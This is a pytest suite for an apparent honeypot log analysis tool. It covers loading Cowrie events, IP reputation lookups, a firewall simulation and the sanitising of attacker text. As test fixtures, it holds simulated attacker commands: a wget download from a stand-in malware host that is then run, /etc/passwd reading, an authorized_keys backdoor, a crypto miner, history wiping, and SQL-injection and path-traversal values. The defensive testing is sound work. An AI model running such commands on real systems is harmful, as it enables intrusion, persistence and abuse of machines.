"""Run with: python -m pytest"""
import ipaddress
import json

import numpy as np
import pandas as pd
import pytest
import requests

from honeylens import clean, collect, config, enrich, features, firewall, malware_images, synthetic, text, viz

IP = "198.18.0.5"


def event(eventid, t, session="s1", ip=IP, **extra):
    return {"eventid": f"cowrie.{eventid}", "session": session, "src_ip": ip, "timestamp": f"2026-12-01T{t}Z", **extra}


# The worked example: two wrong passwords, a login, three commands and a download, in 14 seconds.
ATTACK = [
    event("session.connect", "20:44:00.000000", src_port=4000, dst_port=2222),
    event("client.version", "20:44:00.500000", version="SSH-2.0-libssh2_1.10.0"),
    event("login.failed", "20:44:01.000000", username="ROOT ", password="1234"),
    event("login.failed", "20:44:02.000000", username="root", password="password"),
    event("login.success", "20:44:03.000000", username="root", password="admin"),
    event("command.input", "20:44:05.000000", input="cat /proc/cpuinfo"),
    event("command.input", "20:44:07.000000", input="wget http://malware.example/m"),
    event("session.file_download", "20:44:08.000000", url="http://malware.example/m", shasum="a" * 64),
    event("command.input", "20:44:10.000000", input="./m"),
    event("session.closed", "20:44:14.000000", duration=14.0),
]


@pytest.fixture
def ds(tmp_path):
    d = config.Dataset("synthetic", tmp_path / "synthetic")
    d.raw.mkdir(parents=True)
    return d


@pytest.fixture
def con(ds):
    c = config.connect(ds)
    yield c
    c.close()


def write(ds, lines, name="cowrie.json"):
    (ds.raw / name).write_text("\n".join(x if isinstance(x, str) else json.dumps(x) for x in lines) + "\n", encoding="utf-8")


def load(con, ds, lines):
    write(ds, lines)
    report = collect.load_logs(con, ds.raw)
    features.build_sessions(con)
    return report, features.load_dataset(con, ds)


# --- loading -----------------------------------------------------------------------------------

def test_worked_example(con, ds):
    _, df = load(con, ds, ATTACK)
    r = df.iloc[0]
    assert len(df) == 1
    assert (r.n_login_attempts, r.login_success, r.n_commands, r.n_unique_passwords) == (3, 1, 3, 3)
    assert r.duration_s == 14 and r.downloaded_file == 1
    assert r.attack_type == "Malware download" and r.protocol == "ssh" and r.client_family == "libssh2"
    # 20:44 UTC is 02:14 the next day in India.
    assert r.hour == 2 and r.date == "2026-12-02"


def test_duplicates_bad_lines_and_rerun(con, ds):
    report, _ = load(con, ds, ATTACK + [ATTACK[2], '{"eventid": "cowrie.ses', "[1, 2]"])
    assert report == {"files": 1, "lines": 13, "bad_lines": 2, "duplicate_lines": 1, "new_events": 10}
    again = collect.load_logs(con, ds.raw)
    assert again["new_events"] == 0
    assert con.execute("SELECT COUNT(*) FROM downloads").fetchone()[0] == 1


def test_lost_closing_line_leaves_duration_missing(con, ds):
    _, df = load(con, ds, ATTACK[:-1])
    assert np.isnan(df.loc[0, "duration_s"]) and df.loc[0, "end_ist"] is None


def test_raw_username_kept_but_cleaned_for_analysis(con, ds):
    load(con, ds, ATTACK)
    assert con.execute("SELECT username FROM events WHERE username LIKE 'ROOT%' AND username GLOB 'R*'").fetchone()[0] == "ROOT "
    assert set(features.load_events(con)["username"].dropna()) == {"root"}


@pytest.mark.parametrize("last,expected", [(1, "Scan"), (4, "Brute force"), (5, "Login only"), (7, "Command execution"), (10, "Malware download")])
def test_attack_types(con, ds, last, expected):
    _, df = load(con, ds, ATTACK[:last])
    assert df.loc[0, "attack_type"] == expected


def test_rebuilding_keeps_clusters(con, ds):
    load(con, ds, ATTACK)
    con.execute("UPDATE sessions SET cluster = 3")
    features.build_sessions(con)
    assert con.execute("SELECT cluster FROM sessions").fetchone()[0] == 3


# --- privacy and safety ------------------------------------------------------------------------

def test_exported_files_contain_no_ip(con, ds, monkeypatch, tmp_path):
    monkeypatch.setattr(config, "ROOT", tmp_path)
    load(con, ds, ATTACK)
    features.export(con, ds)
    files = list(ds.outputs.glob("*.csv"))
    assert len(files) == 3 and not any(IP in f.read_text(encoding="utf-8") for f in files)


def test_every_exported_column_is_documented(con, ds):
    _, df = load(con, ds, ATTACK)
    d = features.data_dictionary(df)
    assert list(d["name"]) == list(features.public(df).columns) and (d["meaning"] != "").all()


def test_synthetic_data_never_goes_into_real_dataset(tmp_path):
    (tmp_path / "keep.txt").write_text("x")
    with pytest.raises(ValueError):
        synthetic.generate(config.Dataset("real", tmp_path))
    assert (tmp_path / "keep.txt").exists()


def test_synthetic_run_never_uses_the_network(con, ds, monkeypatch):
    def no_network(*a, **k):
        raise AssertionError("network used")

    monkeypatch.setattr(requests.Session, "request", no_network)
    synthetic.generate(ds, n_ips=30)
    collect.load_logs(con, ds.raw)
    enrich.enrich(con, ds)
    ips = [ipaddress.ip_address(r[0]) for r in con.execute("SELECT src_ip FROM ip_enrichment")]
    assert ips and all(ip in ipaddress.ip_network("198.18.0.0/15") for ip in ips)


def test_synthetic_is_repeatable(tmp_path):
    runs = []
    for name in ("a", "b"):
        d = config.Dataset("synthetic", tmp_path / name)
        synthetic.generate(d, n_ips=40)
        runs.append([p.read_bytes() for p in sorted(d.raw.iterdir())])
    assert runs[0] == runs[1]


# --- lookups -----------------------------------------------------------------------------------

class Reply:
    def __init__(self, status, body=None):
        self.status_code, self.body = status, body

    def json(self):
        return self.body


class FakeHttp:
    def __init__(self, *replies):
        self.replies, self.calls = list(replies), 0

    def get(self, url, **kw):
        assert url.startswith("https://")  # CI-04
        self.calls += 1
        r = self.replies.pop(0)
        if isinstance(r, Exception):
            raise r
        return r


def test_lookup_retries_then_succeeds():
    http = FakeHttp(Reply(503), requests.Timeout(), Reply(200, {"data": {"abuseConfidenceScore": 77}}))
    assert enrich.abuseipdb(http, IP, "k", sleep=lambda s: None) == {"abuse_score": 77, "abuse_status": "ok"}
    assert http.calls == 3


def test_greynoise_unknown_ip_is_not_a_scanner():
    assert enrich.greynoise(FakeHttp(Reply(404)), IP, "k") == {"is_scanner": 0, "scanner_status": "ok"}


def test_quota_leaves_the_rest_pending(con):
    con.executemany("INSERT INTO ip_enrichment (src_ip) VALUES (?)", [(f"198.18.0.{i}",) for i in range(5)])
    http = FakeHttp(Reply(200, {"data": {"abuseConfidenceScore": 5}}), Reply(200, {"data": {"abuseConfidenceScore": 0}}), Reply(429))
    msg = enrich.run_source(con, "abuse_status", lambda ip: enrich.abuseipdb(http, ip, "k"))
    assert msg.startswith("2 of 5") and "quota" in msg
    assert dict(con.execute("SELECT abuse_status, COUNT(*) FROM ip_enrichment GROUP BY 1")) == {"ok": 2, "pending": 3}


def test_bad_key_stops_without_marking_ips_failed(con):
    con.execute("INSERT INTO ip_enrichment (src_ip) VALUES (?)", (IP,))
    msg = enrich.run_source(con, "abuse_status", lambda ip: enrich.abuseipdb(FakeHttp(Reply(401)), ip, "bad"))
    assert "rejected" in msg
    assert con.execute("SELECT abuse_status FROM ip_enrichment").fetchone()[0] == "pending"


def test_blocklist_matching():
    nets = enrich.parse_blocklist("# comment\n198.18.0.0/24\n198.19.5.6 # one\n2001:db8::/32\nnonsense\n\n")
    assert len(nets) == 2
    assert enrich.match_blocklists([IP, "198.19.5.6", "198.19.5.7", "2001:db8::1"], nets) == {IP, "198.19.5.6"}


# --- cleaning ----------------------------------------------------------------------------------

@pytest.mark.parametrize("banner,expected", [("SSH-2.0-libssh2_1.10.0", "libssh2"), ("SSH-2.0-libssh_0.9.6", "libssh"),
                                             ("SSH-2.0-Go", "Go"), ("weird", "Other"), (None, None), (" ", None)])
def test_client_family(banner, expected):
    assert clean.client_family(banner) == expected


def test_shannon():
    assert features.shannon("aaaa") == 0 and features.shannon("abcd") == 2


def test_imputation_fills_every_gap_within_range():
    rng = np.random.default_rng(0)
    x = rng.normal(50, 10, 300)
    df = pd.DataFrame({"y": x + rng.normal(0, 1, 300), "x": x})
    df.loc[::7, "y"] = np.nan
    out = clean.impute(df, "y", ["x"])
    assert out.notna().all().all() and out.min().min() >= df["y"].min() and out.max().max() <= df["y"].max()
    err = clean.imputation_error(df, "y", ["x"])
    assert err["MICE"] < err["mean"]  # y follows x, so MICE should win here


# --- malware images ----------------------------------------------------------------------------

def test_byte_entropy_and_image(tmp_path):
    assert malware_images.entropy(np.bincount([7, 7, 7], minlength=256)) == 0
    assert malware_images.entropy(np.ones(256)) == 8
    src = tmp_path / "in"
    src.mkdir()
    (src / "tiny").write_bytes(b"x")
    (src / "empty").write_bytes(b"")
    (src / "normal").write_bytes(bytes(range(256)) * 10)
    assert malware_images.convert(src, tmp_path / "out") == 2


# --- firewall simulation -----------------------------------------------------------------------

def visits(*rows):
    df = pd.DataFrame(rows, columns=["src_ip", "start", "attack_type"])
    df["start"] = pd.to_datetime(df["start"]).dt.tz_localize("Asia/Kolkata")
    return df.assign(duration_s=60.0)


def test_replay_blocks_until_time_runs_out():
    s = firewall.prepare(visits(("a", "2026-12-01 10:00", "Scan"), ("a", "2026-12-01 10:30", "Scan"),
                                ("a", "2026-12-01 12:00", "Scan"), ("b", "2026-12-01 10:30", "Scan")))
    r = firewall.replay(s, dict.fromkeys(firewall.LEVELS, pd.Timedelta(hours=1)))
    got = {(ip, t.strftime("%H:%M")): b for ip, t, b in zip(r.src_ip, r.start, r.blocked)}
    assert got == {("a", "10:00"): False, ("a", "10:30"): True, ("a", "12:00"): False, ("b", "10:30"): False}


def test_rules_use_training_days_only():
    base = [("a", f"2026-12-{d:02d} 10:00", "Brute force") for d in range(1, 11)] * 2
    later = [("a", f"2026-12-{d:02d} {h:02d}:00", "Brute force") for d in range(11, 16) for h in range(24)]
    s1 = firewall.prepare(visits(*base, ("z", "2026-12-15 00:00", "Scan")))
    s2 = firewall.prepare(visits(*base, *later))
    assert firewall.learn_durations(s1) == firewall.learn_durations(s2)


def test_riskier_levels_are_never_blocked_for_less():
    rows = [("a", f"2026-12-01 {h:02d}:00", "Scan") for h in range(0, 24, 5)] * 5
    rows += [("b", f"2026-12-02 {h:02d}:00", "Malware download") for h in range(24)]
    d = firewall.learn_durations(firewall.prepare(visits(*rows)))
    assert d["low"] <= d["medium"] <= d["high"]


def test_blocklist_size_counts_overlapping_blocks_once():
    rows = [("a", f"2026-12-{d:02d} 12:00", "Scan") for d in range(1, 12)] + [("a", "2026-12-11 12:30", "Scan")]
    r = firewall.replay(firewall.prepare(visits(*rows)), dict.fromkeys(firewall.LEVELS, pd.Timedelta(hours=6)))
    # Replay window: 11 Dec 00:00 to 12:30. "a" is blocked from 12:01, so 29 minutes of the 12.5 hours.
    assert abs(firewall.average_blocklist(r) - (29 / 60) / 12.5) < 1e-9


@pytest.mark.parametrize("command,category", [("wget http://x/y", "download"), ("cat /etc/passwd", "reconnaissance"),
                                              ("echo k >> ~/.ssh/authorized_keys", "persistence"), ("./xmrig -o stratum+tcp://p", "mining"),
                                              ("/bin/busybox ECCHI", "shell access"), ("enable", "shell access"), ("history -c", "cleanup"),
                                              ("passwd root", "persistence"), ("make coffee", "other")])
def test_command_categories(command, category):
    from honeylens import text
    assert text.categorise(command) == category


def test_graph_only_uses_the_selected_sessions(con, ds):
    from honeylens import graph
    other = [dict(e, session="s2", timestamp=e["timestamp"].replace("2026-12-01", "2026-12-03")) for e in ATTACK[:4]]
    _, df = load(con, ds, ATTACK + other)
    scans_only = graph.from_links(graph.load_links(con), df[df["session"] == "s2"])
    assert not any(kind == "file" for kind, _ in scans_only) and graph.file_groups(scans_only) == []
    assert graph.file_groups(graph.build_graph(con, df))


def test_too_little_data_is_refused():
    with pytest.raises(ValueError, match="14 days"):
        firewall.simulate(visits(("a", "2026-12-01", "Scan"), ("a", "2026-12-05", "Scan")))


# --- hostile input -----------------------------------------------------------------------------

@pytest.mark.parametrize("line", [
    json.dumps(event("login.failed", "20:44:01", ip="../../v2/x?y=")), json.dumps(event("login.failed", "20:44:01", ip=["1"])),
    json.dumps(event("login.failed", "20:44:01", ip="fe80::1%/../x")), json.dumps(event("login.failed", "20:44:01", session={"a": 1})),
    json.dumps(event("login.failed", "not-a-time")), json.dumps(event("session.file_download", "20:44:01", shasum="../../x")),
    '{"a":' + "[" * 200_000 + "]" * 200_000 + "}", '{"a":' + "9" * 5000 + "}",
], ids=["path as ip", "list as ip", "zone in ip", "dict as session", "bad time", "path as hash", "deep nesting", "huge number"])
def test_hostile_lines_are_counted_as_bad(con, ds, line):
    write(ds, [line, *ATTACK])
    report = collect.load_logs(con, ds.raw)
    assert (report["bad_lines"], report["new_events"]) == (1, len(ATTACK))


def test_odd_attacker_text_is_stored_not_fatal(con, ds):
    rows = [event("session.connect", "20:44:00", src_port=10**30, dst_port=2222),
            event("login.failed", "20:44:01", username="a\x00b", password="\ud800'); DROP TABLE events;--"),
            event("session.file_download", "20:44:02", url="http://x/\udfff", shasum="a" * 64)]
    report, _ = load(con, ds, rows)
    assert (report["bad_lines"], report["new_events"]) == (0, 3)
    assert con.execute("SELECT password FROM events WHERE password IS NOT NULL").fetchone()[0].startswith("\\ud800')")
    assert con.execute("SELECT src_port FROM events ORDER BY event_id").fetchone()[0] is None


@pytest.mark.parametrize("raw,shown", [
    ("wget http://203.0.113.9/x.sh", "wget http://[ip]/x.sh"), ("tftp 203.0.113.9.", "tftp [ip]."),
    ("curl http://3405803785/x", "curl http://[ip]/x"), ("curl http://0xCB007109/x", "curl http://[ip]/x"),
    ("ping6 2001:db8::1", "ping6 [ip]"), ("wget http://[2001:db8::1]:80/x", "wget http://[[ip]]:80/x"),
    ("date 10:20:30", "date 10:20:30"), ("libssh2_1.10.0", "libssh2_1.10.0"), ("std::string", "std::string"),
    ("\x1b[2Jhi", "\\x1b[2Jhi"), ("\u202egnp.exe", "\\u202egnp.exe"), ("x" * 400, "x" * 300 + "..."),
])
def test_attacker_text_is_made_safe(raw, shown):
    assert text.safe(raw) == shown


def test_ip_after_tokenising_is_hidden():
    assert text.tokenise("tftp 203.0.113.9 -g") == ["tftp", "<ip>", "-g"]


def test_chart_survives_formula_characters():
    viz.plt.switch_backend("Agg")
    fig, ax = viz.plt.subplots()
    viz.bar(ax, pd.Series({"pa$$word": 5, r"$\frac$": 4, "203.0.113.9": 3, "203.0.113.8": 2}), "Most tried password: pa$$word", "Tries")
    fig.canvas.draw()
    assert [b.get_width() for b in ax.patches] == [4, 5, 5]  # the two addresses are merged as [ip]
    viz.plt.close(fig)


def test_api_keys_do_not_follow_redirects():
    seen = []

    class Http:
        def get(self, url, **kw):
            seen.append(kw.get("allow_redirects"))
            return Reply(302)

    assert enrich.abuseipdb(Http(), IP, "k") == {"abuse_status": "failed"}
    assert enrich.greynoise(Http(), IP, "k") == {"scanner_status": "failed"}
    assert seen == [False, False]


def test_small_files_cannot_be_rebuilt_from_their_picture(tmp_path):
    src = tmp_path / "in"
    src.mkdir()
    content = np.random.default_rng(0).integers(0, 256, 4096, dtype=np.uint8)
    (src / ("Z" * 64)).write_bytes(content.tobytes())
    malware_images.convert(src, tmp_path / "out")
    [picture] = (tmp_path / "out").glob("*.png")
    assert "Z" not in picture.stem  # named by hash, not by whatever the file was called
    pixels = np.asarray(malware_images.Image.open(picture)).ravel()
    assert (pixels == content).mean() < 0.05
